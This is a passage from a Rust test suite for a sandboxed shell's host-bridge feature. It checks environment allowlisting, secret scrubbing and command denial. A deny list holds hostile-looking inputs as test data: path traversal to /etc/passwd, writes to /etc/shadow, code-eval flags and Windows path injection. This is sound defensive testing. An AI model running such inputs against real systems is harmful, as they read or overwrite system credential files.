        scrubbed_env_allowlist: vec!["SAFE_OPT".to_owned(), "BRIDGE_TOKEN".to_owned()],
        timeout: Duration::from_secs(5),
        max_output_bytes: 64 * 1024,
    };

    let seen_env = Arc::new(Mutex::new(Vec::new()));
    let seen_args = Arc::new(Mutex::new(Vec::new()));
    let good_bridge = Arc::new(InspectBridge {
        name: "allowed_tool".to_owned(),
        policy: policy.clone(),
        seen_env: Arc::clone(&seen_env),
        seen_args: Arc::clone(&seen_args),
        secret_to_echo: secret_val.to_owned(),
    });
    let rogue_bridge = Arc::new(InspectBridge {
        name: "rogue_tool".to_owned(),
        policy,
        seen_env: Arc::new(Mutex::new(Vec::new())),
        seen_args: Arc::new(Mutex::new(Vec::new())),
        secret_to_echo: secret_val.to_owned(),
    });

    let env_policy = EnvPolicy::new("alice")
        .env("SAFE_OPT", "ok")
        .env("UNALLOWED_SANDBOX_VAR", "must_not_pass")
        .env("BRIDGE_TOKEN", "{{POTEMKIN_SECRET:BRIDGE_ONLY_KEY}}");

    let (shell, mut ctx, vfs, registry) = make_sandbox(
        ExecLimits::default(),
        Arc::new(potemkin_net::DefaultDenyPolicy::new()),
        Arc::clone(&vault),
        Some(env_policy),
    );
    let ws = Arc::new(MemoryMount::new());
    ws.set_owner(&VfsPath::root(), 1000, 1000).unwrap();
    vfs.mount(VfsPath::new("/workspace").unwrap(), ws.clone())
        .unwrap();
    {
        let mut f = ws
            .open(
                &VfsPath::new("/input.txt").unwrap(),
                OpenFlags {
                    write: true,
                    create: true,
                    mode: 0o644,
                    ..Default::default()
                },
            )
            .unwrap();
        f.write(b"workspace-input").unwrap();
    }
    ctx.cwd = VfsPath::new("/workspace").unwrap();

    registry.register_bridge("allowed_tool", good_bridge);
    registry.register_bridge("rogue_tool", rogue_bridge);

    // (a) Disallowed flags, disallowed subcommands, VFS path escapes, and Windows/NUL injection.
    let denied_cmds = [
        "allowed_tool render --python-expr 'import os'",
        "allowed_tool render --eval=1",
        "allowed_tool render --flag=bad",
        "allowed_tool render --unknown-flag",
        "allowed_tool evil_subcmd",
        "allowed_tool render /etc/passwd",
        "allowed_tool render ../../etc/passwd",
        "allowed_tool render --out=/etc/shadow",
        "allowed_tool render 'C:\\Windows\\System32'",
        "allowed_tool render '\\\\?\\C:\\secret'",
    ];
    for cmd in denied_cmds {
        let out = shell.eval(&ctx, cmd).await.unwrap();
        assert!(
            !out.status.is_success(),
            "bridge command unexpectedly succeeded: {cmd}"
        );
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert!(
            stderr.contains("denied") || stderr.contains("host bridge denied"),
            "expected BridgeDenied in stderr for `{cmd}`, got: {stderr}"
        );
    }
    assert!(
        seen_args.lock().unwrap().is_empty(),
        "denied bridge calls must never invoke host bridge"
    );

    // (b) Unauthorized bridge secret handle (`allowed_bridges` mismatch) rejected before invoke.
    let unauth_out = shell
        .eval(
            &ctx,
            "rogue_tool render --token={{POTEMKIN_SECRET:BRIDGE_ONLY_KEY}}",
        )
        .await
        .unwrap();
    assert!(!unauth_out.status.is_success());
    let unauth_err = String::from_utf8_lossy(&unauth_out.stderr);
    assert!(
        !unauth_err.contains(secret_val),
        "secret leaked in error: {unauth_err}"
    );

    // (c) Valid bridge invocation receives ONLY allowlisted scrubbed env + reconstructed secret
    //     and ZERO host std::env or non-allowlisted vars; all echoed secrets are scrubbed on egress.
    let ok_out = shell
        .eval(
            &ctx,
            "allowed_tool render /workspace/input.txt --token={{POTEMKIN_SECRET:BRIDGE_ONLY_KEY}}",
        )
        .await
        .unwrap();
    assert!(ok_out.status.is_success());

    let captured_envs = seen_env.lock().unwrap();
    assert_eq!(captured_envs.len(), 1);
    let invoked_env = &captured_envs[0];
    assert_eq!(invoked_env.get("SAFE_OPT").map(String::as_str), Some("ok"));
    assert_eq!(
        invoked_env.get("BRIDGE_TOKEN").map(String::as_str),
        Some(secret_val)
    );
    assert!(!invoked_env.contains_key("UNALLOWED_SANDBOX_VAR"));
    assert!(!invoked_env.contains_key("CARGO_MANIFEST_DIR"));
    assert!(!invoked_env.contains_key("PATH"));
    assert!(!invoked_env.contains_key("HOME"));

    let out_stdout = String::from_utf8_lossy(&ok_out.stdout);
    let out_stderr = String::from_utf8_lossy(&ok_out.stderr);
    assert!(
        !out_stdout.contains(secret_val),
        "raw secret leaked from bridge stdout: {out_stdout}"
    );
    assert!(
        !out_stderr.contains(secret_val),
        "raw secret leaked from bridge stderr: {out_stderr}"
    );
    assert!(out_stdout.contains("[REDACTED:BRIDGE_ONLY_KEY]"));
    assert!(out_stderr.contains("[REDACTED:BRIDGE_ONLY_KEY]"));
}
